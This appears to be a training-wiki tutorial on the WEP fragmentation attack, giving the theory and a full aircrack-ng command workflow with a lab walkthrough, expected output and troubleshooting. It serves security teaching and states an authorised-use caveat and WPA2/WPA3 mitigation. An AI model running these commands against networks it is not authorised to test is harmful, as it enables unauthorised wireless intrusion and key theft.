# Fragmentation Attack

Part of the [Chop-Chop & Packet Replay Attacks](Readme.md) module. The fragmentation attack recovers a large chunk of WEP keystream (PRGA) from a single captured packet by abusing 802.11 fragmentation, and is usually much faster than Chop-Chop when it works.

## Overview

Like Chop-Chop, the fragmentation attack (published by Bittau, Handley, and Lackey — the "Fragmentation" part of the *Final Nail in WEP's Coffin* paper) recovers **keystream**, not the WEP key. It bootstraps from a tiny amount of known plaintext in one captured frame and, in a handful of round-trips, obtains up to **1500 bytes of PRGA** — enough keystream to forge full-size packets. That keystream is then used with `packetforge-ng` to build an ARP request for IV flooding and final key recovery.

- WEP only
- Recovers ~1500 bytes of keystream, typically in seconds
- Needs just one data frame to start
- Implemented as `aireplay-ng -5`

---

## Theory

The first bytes of every WEP-encrypted LLC/SNAP payload are highly predictable — an `AA AA 03 00 00 00` SNAP header precedes the packet. XORing that known plaintext against the captured ciphertext yields **8 bytes of keystream** for free.

Eight bytes is enough to encrypt one very small 802.11 fragment. WEP permits a frame to be split into up to 16 fragments, each independently encrypted but sharing the same IV/keystream. The attacker sends 16 tiny fragments (each covered by the 8 known keystream bytes), which the AP **reassembles, decrypts, and re-transmits as one larger encrypted frame**. Because the attacker knows the plaintext that was sent, XORing it against the AP's larger relayed ciphertext yields a longer keystream. Iterating this bootstrap grows the keystream from 8 bytes to the full 1500-byte MTU.

> The AP is tricked into doing the encryption work: it re-emits the attacker's chosen plaintext as ciphertext, handing over keystream for that IV.

---

## How It Works

1. Capture one WEP data frame from the target AP.
2. Derive the initial ~8 keystream bytes from the known SNAP/LLC header.
3. Craft 16 fragments whose combined plaintext is known, each encrypted with the short keystream.
4. Inject the fragments; the AP reassembles and relays them as a single encrypted packet.
5. XOR the known sent plaintext against the relayed ciphertext to obtain a longer keystream.
6. Repeat until ~1500 bytes of PRGA are recovered and saved to a `.xor` file.
7. Forge an ARP with `packetforge-ng` using that keystream, replay it, and crack with aircrack-ng.

---

## Commands

Set up monitor mode and identify the target, then fake-authenticate so injection is accepted:

```bash
airmon-ng start wlan0
aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> wlan0mon
```

Run the fragmentation attack:

```bash
aireplay-ng -5 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

| Flag | Meaning |
|---|---|
| `-5` | Fragmentation attack mode |
| `-b` | Target AP MAC (BSSID) |
| `-h` | Source MAC (must match fake-auth MAC) |

On success it writes `fragment-*.xor` containing the recovered keystream. Forge an ARP with it:

```bash
packetforge-ng -0 -a <BSSID> -h <YOUR_MAC> \
  -k 255.255.255.255 -l 255.255.255.255 \
  -y fragment-<timestamp>.xor -w forged-arp.cap
```

Replay to generate IVs and crack:

```bash
aireplay-ng -2 -r forged-arp.cap wlan0mon
airodump-ng --channel <CH> --bssid <BSSID> --write frag wlan0mon
aircrack-ng frag-01.cap
```

---

## Example / Lab Walkthrough

Target `AP 50:D4:F7:47:82:46`, channel 6, attacker MAC `58:A0:23:DD:A3:10`.

```bash
airmon-ng start wlan0
airodump-ng --channel 6 --bssid 50:D4:F7:47:82:46 --write /tmp/frag wlan0mon
aireplay-ng -1 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
aireplay-ng -5 -b 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
```

Accept the offered packet with `y`. Expected output:

```text
Read 214 packets...
Use this packet ? y
Sending fragmented packet
Got RELAYED packet!!
Trying to get 384 bytes of a keystream
...
Saving keystream in fragment-0916-120114.xor
Now you can build a packet with packetforge-ng out of that 1500 bytes keystream
```

Then forge, replay, and crack exactly as in the Commands section.

---

## Best Practices

- Try fragmentation **before** Chop-Chop — it is faster and quieter when the driver and AP cooperate.
- Fake authentication is mandatory; keep the `-h` MAC identical across all steps.
- If the AP does not relay fragments (some firmware blocks fragmentation), fall back to [Chop-Chop](Chop-Chop-Attack.md).
- A single valid ARP keystream is all you need — one `-5` run usually suffices.

---

## Security Considerations

- Demonstrates that WEP leaks keystream from a single frame with no client interaction — WEP must be decommissioned.
- Injection is detectable by wireless IDS; run only on authorised targets.
- Mitigation is protocol replacement with WPA2-AES (CCMP) or WPA3; these use per-packet keys and keyed MICs that defeat fragment re-encryption tricks.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `No answer, repeating` / no RELAYED packet | AP blocks/ignores fragments | Use Chop-Chop instead |
| `Not associated` errors | Fake auth expired | Re-run `aireplay-ng -1` |
| Attack starts but never grows keystream | Wrong channel or weak signal | Lock channel, improve position |
| Forged ARP rejected | `-h` mismatch in packetforge-ng | Match the associated MAC |

---

## References

- Aircrack-ng fragmentation documentation: https://www.aircrack-ng.org/doku.php?id=fragmentation
- Bittau, Handley, Lackey — "The Final Nail in WEP's Coffin" (IEEE S&P 2006)
- packetforge-ng: https://www.aircrack-ng.org/doku.php?id=packetforge-ng

---

## Related
- [Chop-Chop & Packet Replay Attacks](Readme.md) — parent module
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — parent WEP attack workflow
- [Aireplay-ng](../WEP-Cracking-Techniques/Aireplay-ng.md) — provides the `-5` fragmentation mode
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — recovers the key from collected IVs
- [Chop-Chop-Attack](Chop-Chop-Attack.md) — alternative keystream recovery via ICV oracle
- [ARP-Request-Replay-Attack](ARP-Request-Replay-Attack.md) — floods IVs using the forged ARP
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — WEP design weaknesses
